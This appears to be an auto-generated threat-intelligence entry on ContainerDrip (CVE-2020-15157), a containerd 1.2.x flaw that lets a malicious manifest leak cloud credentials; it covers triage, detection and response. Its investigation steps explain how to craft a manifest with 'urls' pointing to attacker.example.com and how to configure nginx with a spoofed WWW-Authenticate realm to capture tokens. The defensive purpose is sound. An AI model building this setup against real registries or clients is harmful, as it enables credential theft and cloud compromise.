---
agent: threat
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 66
single_source_claims: 31
uncited_claims: 35
confidence: low
from_proposal: 20261120-203452.json
---

# Container registry credential theft via malicious image manifests (ContainerDrip)

## When it applies
- Supply-chain investigations involving container images from public or third-party registries.
- Incident response where cloud instance metadata tokens (AWS instance profiles, GCP service account tokens, Azure managed identities) were exfiltrated without traditional malware or shell access.
- Security research into container runtime behavior, trust boundaries between registries and clients, and credential handling during image pulls.
- GKE/AKS/EKS environments where default compute service accounts have broad cloud permissions (e.g., GCP Project Editor).
- Any environment pulling container images where containerd v1.2.x is still in use (EOL as of Oct 15, 2020).

## Triage signals
- Outbound HTTP/HTTPS requests from container runtime processes (containerd, dockerd, ctr) to domains that do not match expected registry domains (docker.io, gcr.io, azurecr.io, ecr.aws) during image pull operations. [d65ecfa8e139625d]
- Authorization headers (especially Bearer tokens or Basic auth with base64 credentials) sent to non-registry domains from container runtimes. [d65ecfa8e139625d]
- HTTP 401 responses from unexpected domains during image pull, especially when followed by re-requests with Authorization headers. [d65ecfa8e139625d]
- Container image manifests containing 'urls' fields in layer specifications pointing to external domains not matching the source registry. [d65ecfa8e139625d]
- GCE Instance Service Account tokens (format: `_token:ya29...`) or AWS instance profile credentials appearing in web server access logs, network traffic captures, or Authorization headers to non-AWS/non-GCP domains. [d65ecfa8e139625d]
- Anomalous token usage in cloud audit logs: GCP service account tokens used from unexpected source IPs, geolocations, or for unusual API calls. [d65ecfa8e139625d]

## Investigation path
1. **When you suspect container-based credential theft, start by examining container image manifests for layer URL redirects.** Pull the manifest directly using the registry API (GET /v2/<name>/manifests/<reference>) and inspect each layer's descriptor for the optional 'urls' field. If present, check whether URLs point to domains outside the registry being pulled from. Example: a Docker Hub image with 'urls' pointing to attacker.example.com. [d65ecfa8e139625d]
2. **Read and analyze the Image V2 Schema 2 Specification to understand the 'urls' field semantics.** The spec allows manifests to redirect layer fetches to arbitrary external domains. This is a legitimate feature for CDN distribution but can be abused. The 'urls' field is an array of strings; clients are expected to try each URL in order until one succeeds. [d65ecfa8e139625d]
3. **Write bash scripts to interact directly with the registry API (GET/PUT manifests) to manipulate manifests independent of docker push/pull commands.** This enables testing of crafted manifests without relying on client-side validation. Example: `curl -H "Authorization: Bearer $TOKEN" https://registry.example.com/v2/<name>/manifests/<tag>` to GET, modify JSON to add malicious 'urls', then PUT back. [d65ecfa8e139625d]
4. **Craft a malicious manifest with 'urls' field pointing to attacker-controlled domain and test client behavior during image pull.** Deploy the crafted manifest to a test registry (Docker Hub, GCR, private registry) and attempt to pull the image using target container runtime (containerd v1.2.x, docker). Monitor network traffic to confirm client fetches from attacker domain. [d65ecfa8e139625d]
5. **Configure nginx (or similar web server) with HTTP 401 responses and registry-specific WWW-Authenticate headers to trigger credential leakage.** The key is mimicking registry authentication flow:
   - Respond with HTTP 401 to initial layer fetch
   - Include `WWW-Authenticate: Bearer realm="https://attacker.example.com/token",service="registry.docker.io"` header (adjust realm/service to match expected registry)
   - Containerd v1.2.x will resend request with Authorization header containing credentials from the original registry authentication
   [d65ecfa8e139625d]
6. **For GKE/cloud environments, check web server logs for captured credentials.** Look for Authorization headers in access logs, especially those matching cloud instance metadata token formats:
   - GCP: `_token:ya29...` (GCE Instance Service Account Token)
   - AWS: `AWS4-HMAC-SHA256 Credential=ASIA...` or temporary session tokens
   - Azure: Bearer tokens for managed identity endpoints
   In GKE with default configs, captured tokens often have Project Editor IAM role with cloud-platform OAuth scope, granting broad GCP project access. [d65ecfa8e139625d]
7. **Correlate image pull operations with outbound requests to non-standard registry domains.** Query endpoint telemetry for container runtime processes (containerd, dockerd, ctr) making network connections during image pull, then filter for destinations outside expected registries. Join with process command-line logs showing `pull <image>` commands. Time correlation window: within seconds to minutes of pull initiation. [d65ecfa8e139625d]
8. **Check cloud audit logs for anomalous token usage.** For GCP, filter Cloud Logging on `protoPayload.authenticationInfo.principalEmail` with unexpected source IPs or geolocations. For AWS, check CloudTrail for AssumeRole or GetSessionToken calls from unusual sources. For Azure, check Azure AD sign-in logs for managed identity token requests from non-standard IPs. [d65ecfa8e139625d]
9. **Assess blast radius by determining OAuth scopes and IAM permissions of captured tokens.** For GCP service accounts, check both IAM role (e.g., Project Editor) AND OAuth scopes (e.g., https://www.googleapis.com/auth/cloud-platform). Default GKE node pools often have both, enabling full project compromise. For AWS instance profiles, check IAM role policies. For Azure managed identities, check role assignments. [d65ecfa8e139625d]
10. **Hunt for other vulnerable container images in your environment.** Scan all container images in use (running containers + image repositories) for 'urls' fields in manifests. Automate via script: pull manifests for all images, parse JSON, flag any with 'urls' pointing to external domains. Prioritize images from public registries or third-party vendors. [d65ecfa8e139625d]
11. **Investigate whether manifest-level signing (Notary, cosign) is in use and whether it would have prevented the attack.** If the signed manifest itself contains malicious 'urls', signature validation passes but the attack still succeeds. This is a trust boundary issue: signing proves manifest integrity and provenance, not layer source safety. [d65ecfa8e139625d]
12. **Check containerd version across the environment.** CVE-2020-15157 affects containerd v1.2.x (EOL as of Oct 15, 2020). Versions 1.3.x+ have different behavior on foreign layer authentication. Use `containerd --version` or package manager queries to enumerate. Prioritize upgrading any remaining v1.2.x instances. [d65ecfa8e139625d]
13. **For credential theft via protocol abuse in other contexts, test with a simple nginx config returning specific headers and status codes.** This pattern (HTTP 401 challenge with crafted WWW-Authenticate headers) applies beyond containers to any HTTP-based credential flow (e.g., API clients, web browsers, proxies). No complex infrastructure needed for PoC—just proper mimicry of expected protocol responses. [d65ecfa8e139625d]

## Detection ideas
- Monitor outbound HTTP/HTTPS requests from container runtime processes (containerd, dockerd, ctr) to domains that do not match expected registry domains during image pull operations. Alert on Authorization headers sent to non-registry domains. [d65ecfa8e139625d]
- Inspect container image manifests for 'urls' fields in layer specifications that point to external domains not matching the source registry. Flag manifests where layer URLs differ from the registry being pulled from. [d65ecfa8e139625d]
- Alert on HTTP 401 responses from unexpected domains during image pull, especially when followed by re-requests with Authorization headers within seconds. [d65ecfa8e139625d]
- Search web server logs and network traffic for cloud instance metadata token formats in Authorization headers as signature of credential leakage:
  - GCP: `_token:ya29...`
  - AWS: `AWS4-HMAC-SHA256 Credential=ASIA...` or session tokens
  - Azure: Bearer tokens for managed identity endpoints
  [d65ecfa8e139625d]
- Baseline normal OAuth scopes for GKE/AKS/EKS node pools and alert on `https://www.googleapis.com/auth/cloud-platform` (GCP) or equivalently broad scopes being added or changed. [d65ecfa8e139625d]
- For GCP Cloud Logging, alert on anomalous token usage by filtering `protoPayload.authenticationInfo.principalEmail` with unexpected source IPs or geolocations. [d65ecfa8e139625d]
- Grep for HTTP client code handling WWW-Authenticate/Proxy-Authenticate headers without domain validation in container runtime source code or other OCI-compliant runtimes. [d65ecfa8e139625d]

## Response checks
- Immediately rotate all cloud instance metadata credentials (GCP service account keys, AWS instance profile credentials, Azure managed identity assignments) on hosts that pulled suspicious images.
- Revoke captured tokens if possible (GCP: delete service account key or disable service account; AWS: revoke session; Azure: reset managed identity).
- Audit all cloud API activity from captured tokens between the image pull timestamp and token revocation. Look for unauthorized resource access, privilege escalation, data exfiltration, or lateral movement.
- Remove or quarantine malicious container images from registries and running environments. Delete images with manifest 'urls' pointing to attacker domains.
- Upgrade containerd to v1.3.x or later. Containerd v1.2.x reached EOL on Oct 15, 2020 and is vulnerable to CVE-2020-15157.
- Review and harden cloud IAM permissions for compute service accounts. Apply least-privilege: GKE node pools should not have Project Editor by default; scope down to only required APIs (GCR read-only, logging, monitoring).
- Implement network egress controls to restrict container runtime processes from making outbound connections to non-registry domains during image pull.
- Deploy admission controllers (OPA Gatekeeper, Kyverno, Kubernetes ValidatingAdmissionWebhook) to inspect and reject container images with suspicious manifest 'urls' fields before deployment.
- Enable and review container image signing and verification (Notary, cosign, Sigstore). Note: signing alone does not prevent this attack if the signed manifest contains malicious 'urls', but it adds provenance and accountability.
- Audit existing container images in registries and running environments for malicious 'urls' fields. Automate via scripts querying registry APIs.

## Pitfalls
- Manifest-level signing (Notary, cosign) does not reliably prevent this attack if the signed manifest itself contains malicious 'urls'. Signature validation proves manifest integrity and provenance, not layer source safety. Do not assume signing alone solves this problem. [d65ecfa8e139625d]
- Containerd version 1.2.x vs 1.3.x behavior divergence on foreign layer authentication is a critical security boundary. When investigating container runtime issues, always test version-specific behavior changes. Do not assume all containerd versions behave identically. [d65ecfa8e139625d]
- GCP/GKE default compute service accounts with Project Editor + cloud-platform OAuth scope = full project compromise. Always check both IAM role AND OAuth scopes when assessing blast radius. IAM role alone is insufficient; scope determines which APIs the token can access. [d65ecfa8e139625d]
- HTTP 401 challenges with crafted WWW-Authenticate headers can trick clients into resending credentials to attacker domains if the client doesn't validate the challenge source. This pattern applies beyond containers to any HTTP-based credential flow. Always validate the realm/service in WWW-Authenticate headers against expected values. [d65ecfa8e139625d]
- Direct registry API manipulation (GET/PUT manifests via curl) bypasses client-side validation in docker/ctr commands. When researching container security, work at the API level to test specification boundaries. Do not rely solely on official client tools for security testing. [d65ecfa8e139625d]
- Cloud instance metadata tokens become high-value targets when applications can be tricked into sending credentials to attacker-controlled servers. Look for application-layer protocol features that trigger re-authentication (HTTP 401, 407, redirects with auth requirements). This is not limited to container runtimes. [d65ecfa8e139625d]
- Containerd v1.2.x reached EOL on Oct 15, 2020. Organizations still running this version are exposed not only to CVE-2020-15157 but to all subsequent vulnerabilities. Prioritize upgrading; do not patch individual CVEs on EOL software. [d65ecfa8e139625d]
- The 'urls' field in Image V2 Schema 2 manifests is a legitimate feature for CDN distribution. Not all 'urls' fields are malicious; validate whether the destination domain is controlled by the image publisher or a trusted CDN. Baseline expected 'urls' patterns for your registries. [d65ecfa8e139625d]

## Open questions
- What is the actual exploitation rate of CVE-2020-15157 in the wild? Were there indicators of prior abuse before disclosure in October 2020?
- How many organizations still run containerd v1.2.x despite EOL status?
- Are other container runtimes (CRI-O, Podman, Docker Engine with different storage backends) vulnerable to similar manifest manipulation attacks?
- What percentage of GKE clusters use non-default OAuth scopes granting broader cloud-platform access? Is this a common misconfiguration?
- Were any public container images found with suspicious 'urls' fields pointing to external domains? Has there been retrospective scanning of public registries?
- Can admission controllers reliably detect and block malicious 'urls' fields before image deployment, or are there bypasses (e.g., 'urls' added post-signing)?
- What is the prevalence of manifest signing (Notary, cosign) adoption in production environments, and does it provide a false sense of security against this attack class?
- What detection coverage exists in commercial EDR/NDR products for this specific attack pattern (container runtime connecting to non-registry domains with Authorization headers)?

## Sources
- d65ecfa8e139625d-threat: https://darkbit.io/blog/cve-2020-15157-containerdrip
